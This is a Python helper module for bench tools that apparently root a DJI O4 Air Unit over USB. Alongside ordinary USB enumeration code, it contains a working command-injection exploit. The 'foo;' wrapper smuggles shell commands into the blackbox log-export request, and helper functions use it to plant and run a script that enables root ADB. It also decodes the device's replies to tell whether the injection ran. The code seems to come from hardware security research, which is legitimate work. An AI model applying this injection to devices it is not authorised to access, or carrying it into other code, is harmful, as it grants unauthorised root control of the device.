#!/usr/bin/env python3
"""Shared helpers for the O4 Air Unit / O4 Air Unit Pro bench tools.

Pure-stdlib functions live here so the offline tests do not need pyusb or a
connected device. USB discovery and transport selection import pyusb lazily
through ``tools/duml``.
"""
from __future__ import annotations

import os
import sys
from pathlib import Path

REPO = Path(__file__).resolve().parents[2]
sys.path.insert(0, str(REPO / "tools" / "duml"))

VID_DJI = 0x2CA3
O4_PRODUCT_PREFIX = "O4"
IFACE_CLASS, IFACE_SUBCLASS, IFACE_PROTOCOL = 0xFF, 0x43, 0x01
EP_OUT, EP_IN = 0x04, 0x85

# Host ids observed on the O4 air side (findings/o4/o4-air-unit-hardware.md
# and findings/o4/sdr2-dt501-hardware.md). Labels are read-only hints; verify
# against the unit's own dji.json before relying on a new build.
O4_KNOWN_TARGETS: dict[int, str] = {
    0x00: "broadcast",
    0x07: "network",
    0x08: "ve_air?",
    0x09: "uav?",
    0x0F: "host_0f",
    0x1D: "blackbox",
    0x1F: "identity_a",
    0x28: "device_info",
    0x29: "uav?",
    0x48: "ve_air",
    0x4B: "host_4b",
    0x68: "serial",
    0x88: "host_88",
    0xE0: "host_e0",
}

BLACKBOX_SET, BLACKBOX_ID = 0x19, 0x31
BLACKBOX_SRC = 0x0A
BLACKBOX_DST_O4 = 0x1D

BOOT_ADB_SCRIPT = (
    "setprop service.adb.root 1;"
    "setprop sys.usb.config none;"
    "sleep 2;"
    "setprop sys.usb.config rndis,mass_storage,bulk,acm,adb"
)


def build_blackbox_payload(client_string: str) -> bytes:
    """Payload ``01 02 00 <len> <string> 00`` for ``19/31`` log export."""
    b = client_string.encode("utf-8")
    if b"\x00" in b:
        raise ValueError("client string must not contain NUL")
    if len(b) > 254:
        raise ValueError(f"client string too long ({len(b)} > 254)")
    return bytes([0x01, 0x02, 0x00, len(b) & 0xFF]) + b + b"\x00"


def inject_client_string(command: str) -> str:
    """Wrap a shell command after the ``foo;`` grep delimiter."""
    if "\x00" in command:
        raise ValueError("command must not contain NUL")
    full = f"foo;{command}"
    if len(full.encode("utf-8")) > 254:
        raise ValueError(f"injected command too long ({len(full.encode())} > 254)")
    return full


def write_boot_adb_client_string() -> str:
    """Client string that plants ``/data/dji/boot-adb.sh`` (session only)."""
    return inject_client_string(
        "mkdir -p /data/dji;"
        f"printf '{BOOT_ADB_SCRIPT}' > /data/dji/boot-adb.sh"
    )


def verify_boot_adb_client_string() -> str:
    """Read-only check that the planted script exists and is non-empty."""
    return inject_client_string("test -s /data/dji/boot-adb.sh")


def run_boot_adb_client_string() -> str:
    """Client string that runs the planted ADB-composition script."""
    return inject_client_string("sh /data/dji/boot-adb.sh")


def reply_byte(payload: bytes) -> int | None:
    """First payload byte of a 19/31 reply, or None for an empty reply."""
    return payload[0] if payload else None


def reply_tag(payload: bytes) -> str:
    """Human-readable meaning of a 19/31 reply byte."""
    code = reply_byte(payload)
    if code is None:
        return "silent"
    tags = {
        0x00: "00 (system() rc 0, injected command ran)",
        0xE8: "e8 (shell ran, grep matched nothing / non-zero rc)",
        0xD6: "d6 (filtered - metacharacters rejected)",
        0xD7: "d7 (exporter busy - retry)",
        0xE0: "e0 (no handler at this destination)",
    }
    return tags.get(code, f"{code:02x} (unknown - raw {payload.hex()})")


def handler_alive(payload: bytes) -> bool:
    """Whether a 19/31 probe proves the handler executed a shell."""
    return reply_byte(payload) in (0x00, 0xE8)


def enumerate_dji_usb() -> list[dict]:
    """Read-only pyusb enumeration of all DJI USB devices and interfaces."""
    try:
        import usb.core
    except ImportError as exc:  # pragma: no cover - environment issue
        raise RuntimeError(
            "pyusb is not installed in this python; install with: pip install pyusb"
        ) from exc

    out: list[dict] = []
    devs = list(usb.core.find(find_all=True, idVendor=VID_DJI) or [])
    for dev in devs:
        try:
            product = dev.product or ""
        except Exception:  # noqa: BLE001
            product = ""
        try:
            serial = dev.serial_number or ""
        except Exception:  # noqa: BLE001
            serial = ""
        ifaces: list[dict] = []
        try:
            cfg = dev.get_active_configuration()
        except Exception:  # noqa: BLE001
            cfg = None
        if cfg is not None:
            for itf in cfg:
                eps = sorted(ep.bEndpointAddress for ep in itf)
                ifaces.append({
                    "number": itf.bInterfaceNumber,
                    "class": (itf.bInterfaceClass, itf.bInterfaceSubClass,
                              itf.bInterfaceProtocol),
                    "endpoints": [f"0x{e:02x}" for e in eps],
                })
        out.append({
            "vid": dev.idVendor,
            "pid": dev.idProduct,
            "bus": dev.bus,
            "address": dev.address,
            "product": product,
            "serial": serial,
            "interfaces": ifaces,
        })
    return out


def open_transport(product_prefix: str = O4_PRODUCT_PREFIX,
                   bus: int | None = None, address: int | None = None):
    """Open the DUML transport, pinned to an O4 product prefix by default."""
    from duml.transport import UsbTransport

    return UsbTransport.find(
        vid=VID_DJI,
        product_prefix=product_prefix or None,
        bus=bus,
        address=address,
    )


def adb_env() -> dict[str, str]:
    """Strip desktop AppImage LD_* pollution for adb subprocesses."""
    return {k: v for k, v in os.environ.items()
            if not k.startswith(("LD_LIBRARY_PATH", "LD_PRELOAD"))}
